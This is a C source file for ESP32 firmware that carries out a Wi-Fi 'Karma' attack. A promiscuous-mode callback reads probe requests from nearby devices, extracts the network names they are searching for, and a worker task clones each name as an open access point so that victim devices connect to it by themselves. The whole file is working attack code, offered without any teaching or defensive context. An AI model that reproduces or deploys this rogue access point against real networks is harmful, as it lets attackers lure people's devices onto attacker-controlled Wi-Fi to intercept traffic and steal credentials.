#include "karma_attack.h"
#include "esp_log.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/semphr.h"
#include "freertos/task.h"
#include "settings_mgr.h"
#include "sniffer_mux.h"
#include "wifi_manager.h"
#include <string.h>

static const char *TAG = "karma";

static volatile bool s_running = false;
static SemaphoreHandle_t s_mutex = NULL;
static bool s_pending_clone = false;
static char s_pending_ssid[33] = {0};

/* Original SoftAP config restored when karma stops */
static char s_orig_ssid[33] = {0};
static char s_orig_password[65] = {0};
static uint8_t s_orig_channel = 1;
static bool s_orig_saved = false;

/* 802.11 MAC Header structure for sniffing */
typedef struct {
  uint16_t frame_ctrl;
  uint16_t duration;
  uint8_t addr1[6];
  uint8_t addr2[6];
  uint8_t addr3[6];
  uint16_t seq_ctrl;
} sniffer_mac_header_t;

static void karma_worker_task(void *pvParam) {
  while (s_running) {
    if (s_pending_clone) {
      char ssid_copy[33] = {0};
      if (xSemaphoreTake(s_mutex, pdMS_TO_TICKS(100)) == pdTRUE) {
        strncpy(ssid_copy, s_pending_ssid, sizeof(ssid_copy) - 1);
        s_pending_clone = false;
        xSemaphoreGive(s_mutex);
      }

      if (ssid_copy[0] != '\0') {
        ESP_LOGW(TAG, "KARMA WORKER: Cloning SSID '%s' (open AP, runtime only)",
                 ssid_copy);
        /* Do NOT persist to NVS — restore original when karma stops */
        wifi_manager_apply_ap_config(ssid_copy, "", 0);
      }
    }
    vTaskDelay(pdMS_TO_TICKS(500));
  }
  vTaskDelete(NULL);
}

static void karma_sniffer_cb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (!s_running || s_pending_clone || type != WIFI_PKT_MGMT)
    return;

  wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
  if (pkt->rx_ctrl.sig_len < 24)
    return;

  sniffer_mac_header_t *mac_hdr = (sniffer_mac_header_t *)pkt->payload;

  /* Probe Request (Type 0, Subtype 4) */
  uint8_t fc_type = (mac_hdr->frame_ctrl >> 2) & 0x03;
  uint8_t fc_subtype = (mac_hdr->frame_ctrl >> 4) & 0x0F;

  if (fc_type == 0 && fc_subtype == 4) {
    uint8_t *payload = pkt->payload + 24;
    size_t payload_len = pkt->rx_ctrl.sig_len - 24;

    char ssid[33] = {0};
    bool has_ssid = false;

    size_t offset = 0;
    while (offset + 1 < payload_len) {
      uint8_t tag_id = payload[offset];
      uint8_t tag_len = payload[offset + 1];

      if (offset + 2 + tag_len > payload_len)
        break;

      if (tag_id == 0) {
        if (tag_len > 0 && tag_len <= 32) {
          memcpy(ssid, &payload[offset + 2], tag_len);
          ssid[tag_len] = '\0';
          has_ssid = true;
        }
        break;
      }
      offset += 2 + tag_len;
    }

    if (has_ssid && strlen(ssid) > 0) {
      wifi_config_t current_conf;
      if (esp_wifi_get_config(WIFI_IF_AP, &current_conf) == ESP_OK) {
        if (strcmp((char *)current_conf.ap.ssid, ssid) == 0)
          return;
      }

      if (xSemaphoreTake(s_mutex, 0) == pdTRUE) {
        ESP_LOGW(TAG, "KARMA: Intercepted probe for '%s'. Scheduling clone...",
                 ssid);
        strncpy(s_pending_ssid, ssid, 32);
        s_pending_ssid[32] = '\0';
        s_pending_clone = true;
        xSemaphoreGive(s_mutex);
      }
    }
  }
}

esp_err_t karma_attack_start(void) {
  if (s_running)
    return ESP_OK;

  if (s_mutex == NULL) {
    s_mutex = xSemaphoreCreateMutex();
  }

  /* Snapshot original SoftAP so we can restore on stop */
  const app_settings_t *cfg = settings_get();
  if (cfg && !s_orig_saved) {
    strncpy(s_orig_ssid, cfg->ap_ssid, sizeof(s_orig_ssid) - 1);
    strncpy(s_orig_password, cfg->ap_password, sizeof(s_orig_password) - 1);
    s_orig_channel = cfg->ap_channel;
    s_orig_saved = true;
  }

  s_running = true;
  s_pending_clone = false;

  esp_err_t err = sniffer_mux_register(karma_sniffer_cb);
  if (err != ESP_OK) {
    s_running = false;
    return err;
  }

  xTaskCreate(karma_worker_task, "karma_worker", 4096, NULL, 4, NULL);

  ESP_LOGI(TAG, "Karma attack started. Waiting for probe requests...");
  return ESP_OK;
}

esp_err_t karma_attack_stop(void) {
  if (!s_running)
    return ESP_OK;

  s_running = false;
  sniffer_mux_unregister(karma_sniffer_cb);

  if (s_orig_saved) {
    wifi_manager_apply_ap_config(s_orig_ssid, s_orig_password, s_orig_channel);
    s_orig_saved = false;
  }

  ESP_LOGI(TAG, "Karma attack stopped. SoftAP restored.");
  return ESP_OK;
}

bool karma_attack_is_running(void) { return s_running; }
